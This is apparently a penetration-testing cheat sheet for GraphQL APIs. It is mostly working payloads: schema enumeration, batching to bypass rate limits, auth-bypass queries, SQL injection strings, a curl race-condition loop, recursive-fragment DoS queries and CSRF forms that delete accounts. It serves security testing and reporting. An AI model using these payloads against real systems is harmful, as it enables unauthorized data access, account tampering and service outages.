# Advanced GraphQL Exploitation Techniques

## Beyond IDORs - Advanced Attack Vectors

### 1. **Schema Harvesting & Hidden Endpoints**

#### Technique: Introspection Mining
Even if you've checked introspection, dig deeper:
```graphql
# Get deprecated fields (often still functional)
query {
  __type(name: "User") {
    fields(includeDeprecated: true) {
      name
      isDeprecated
      deprecationReason
    }
  }
}
```

#### Technique: Type Enumeration
```graphql
# Enumerate all types
query { __schema { types { name kind } } }

# Check each type for sensitive fields
query { __type(name: "Admin") { fields { name } } }
query { __type(name: "Internal") { fields { name } } }
query { __type(name: "Debug") { fields { name } } }
```

### 2. **Batching & Aliasing Attacks**

#### Technique: Rate Limit Bypass via Aliasing
```graphql
query {
  req1: sensitiveData(id: 1) { data }
  req2: sensitiveData(id: 2) { data }
  req3: sensitiveData(id: 3) { data }
  # ... repeat 1000 times in single request
}
```

#### Technique: Array-based Batching
```graphql
query {
  users(ids: [1,2,3,4,5,...,10000]) {
    id
    email
    privateData
  }
}
```

### 3. **Authentication & Authorization Bypass**

#### Technique: Field-Level Auth Bypass
```graphql
# Request might be authorized, but individual fields might not check auth
query {
  publicProfile(id: 1) {
    name
    email
    password  # Sometimes not protected!
    apiKey    # Check every sensitive field
    ssn
  }
}
```

#### Technique: Mutation vs Query Auth Mismatch
```graphql
# Sometimes mutations have weaker auth than queries
mutation {
  updateUserRole(userId: 1, role: "admin") {
    id
    role
  }
}
```

#### Technique: Subscription Auth Bypass
```graphql
# Subscriptions often have different auth logic
subscription {
  userUpdated(userId: 1) {
    id
    email
    password
  }
}
```

### 4. **Injection Attacks**

#### Technique: Second-Order SQL Injection
```graphql
# First request - inject payload
mutation {
  updateProfile(name: "admin' OR '1'='1' --") {
    success
  }
}

# Second request - trigger injection
query {
  searchUsers(query: "admin") {
    id
    name
  }
}
```

#### Technique: GraphQL Injection in Variables
```json
{
  "query": "query($id: ID!) { user(id: $id) { email } }",
  "variables": {
    "id": "1) { email password } } fake(id: 1"
  }
}
```

### 5. **Business Logic Exploitation**

#### Technique: Race Conditions
```bash
# Send multiple identical mutations simultaneously
for i in {1..100}; do
  curl -X POST https://target.com/graphql \
    -H "Content-Type: application/json" \
    -d '{"query":"mutation { redeemCoupon(code: \"DISCOUNT\") { success } }"}' &
done
```

#### Technique: State Manipulation
```graphql
# Try to manipulate order of operations
mutation {
  m1: withdrawMoney(amount: 1000) { balance }
  m2: depositMoney(amount: 1000) { balance }
  m3: withdrawMoney(amount: 1000) { balance }
}
```

#### Technique: Negative Values & Overflow
```graphql
mutation {
  transferMoney(from: 1, to: 2, amount: -1000) { success }
  addToCart(productId: 1, quantity: -5) { total }
  updatePrice(productId: 1, price: -100) { success }
}
```

### 6. **Information Disclosure**

#### Technique: Error-Based Enumeration
```graphql
# Valid user - different error
query { user(email: "exists@test.com") { id } }

# Invalid user - different error
query { user(email: "notexist@test.com") { id } }
```

#### Technique: Timing Attacks
```python
import time
import requests

def timing_attack(email):
    start = time.time()
    # Query with email
    requests.post(url, json={"query": f'query {{ user(email: "{email}") {{ id }} }}'})
    return time.time() - start

# Valid emails take longer to process
```

#### Technique: Verbose Error Messages
```graphql
# Trigger errors to leak information
query {
  user(id: "' OR 1=1--") { id }
}
# Error might reveal: "SQL syntax error near..."
```

### 7. **Denial of Service**

#### Technique: Recursive Fragments
```graphql
query {
  ...Fragment1
}

fragment Fragment1 on Query {
  ...Fragment2
}

fragment Fragment2 on Query {
  ...Fragment1
}
```

#### Technique: Expensive Computations
```graphql
query {
  users(limit: 999999) {
    posts(limit: 999999) {
      comments(limit: 999999) {
        replies(limit: 999999) {
          id
        }
      }
    }
  }
}
```

### 8. **CSRF on Mutations**

#### Technique: GET-based GraphQL CSRF
```html
<!-- If GraphQL accepts GET requests -->
<img src="https://target.com/graphql?query=mutation{deleteAccount{success}}">
```

#### Technique: POST-based CSRF (if no CSRF token)
```html
<form action="https://target.com/graphql" method="POST" enctype="text/plain">
  <input name='{"query":"mutation{deleteAccount{success}}","variables":{}}' value=''>
</form>
<script>document.forms[0].submit();</script>
```

### 9. **Advanced Enumeration**

#### Technique: Field Suggestion Fuzzing
```python
# GraphQL suggests correct field names on typos
common_fields = ['password', 'apiKey', 'token', 'secret', 'admin', 'internal']

for field in common_fields:
    # Try typos
    typos = [field[:-1], field + 'x', field.replace('a', 'e')]
    for typo in typos:
        query = f'query {{ user(id: 1) {{ {typo} }} }}'
        # Check response for field suggestions
```

#### Technique: Mutation Discovery
```graphql
# List all mutations
query {
  __schema {
    mutationType {
      fields {
        name
        args {
          name
          type { name }
        }
      }
    }
  }
}
```

### 10. **Chaining Vulnerabilities**

#### Example: IDOR + Batching + Info Disclosure
```graphql
query {
  u1: user(id: 1) { id email ssn creditCard }
  u2: user(id: 2) { id email ssn creditCard }
  u3: user(id: 3) { id email ssn creditCard }
  # ... enumerate all users in one request
}
```

#### Example: Auth Bypass + Privilege Escalation
```graphql
# Step 1: Access admin query without auth
query {
  adminPanel {
    users { id }
  }
}

# Step 2: Escalate privileges
mutation {
  updateUser(id: 1, role: "admin") {
    id
    role
  }
}
```

## Practical Testing Workflow

### Phase 1: Reconnaissance
1. Extract full schema via introspection
2. Identify all queries, mutations, subscriptions
3. Map out types and relationships
4. Find sensitive field names
5. Check for deprecated fields

### Phase 2: Authentication Testing
1. Test without auth token
2. Test with expired token
3. Test with another user's token
4. Test field-level authorization
5. Test mutation authorization separately

### Phase 3: Injection Testing
1. SQL injection in all string arguments
2. NoSQL injection in filter arguments
3. Command injection in file/path arguments
4. XSS in all input fields
5. Template injection

### Phase 4: Business Logic
1. Negative values in numeric fields
2. Zero/null values
3. Extremely large values
4. Race conditions on mutations
5. State manipulation

### Phase 5: DoS Testing
1. Deeply nested queries (depth 20+)
2. Wide queries (duplicate fields 100+)
3. Batching (100+ queries)
4. Circular fragments
5. Large pagination limits

### Phase 6: Advanced Exploitation
1. CSRF on mutations
2. Subscription hijacking
3. File upload vulnerabilities
4. Information disclosure via errors
5. Timing attacks for enumeration

## Tools & Automation

### Burp Suite Extensions
- InQL Scanner
- GraphQL Raider
- Introspection GraphQL

### Standalone Tools
```bash
# GraphQLmap
python3 graphqlmap.py -u https://target.com/graphql

# BatchQL
python3 batch_attack.py -u https://target.com/graphql -q query.txt

# GraphQL Cop (security audit)
graphql-cop -t https://target.com/graphql
```

### Custom Scripts
Use the provided `graphql_toolkit.py` for:
- Automated introspection
- Batch testing
- Injection fuzzing
- Auth bypass testing

## Pro Tips

1. **Always check subscriptions** - Often overlooked and have weaker security
2. **Test with different HTTP methods** - GET, POST, PUT
3. **Check for multiple endpoints** - /graphql, /api/graphql, /v1/graphql
4. **Look for GraphQL Playground/GraphiQL** - Often exposed in production
5. **Test file upload mutations** - Path traversal, malicious files
6. **Check CORS configuration** - Might allow unauthorized origins
7. **Test with different content types** - application/json, application/graphql
8. **Look for debug/internal types** - Often contain sensitive operations
9. **Chain vulnerabilities** - Combine IDOR + batching for maximum impact
10. **Document everything** - GraphQL bugs can be complex to explain

## Report Writing Tips

When reporting GraphQL vulnerabilities:
1. Include the full query/mutation
2. Show the response demonstrating the issue
3. Explain the business impact
4. Provide steps to reproduce
5. Suggest remediation
6. Rate severity appropriately (batching + IDOR = High/Critical)
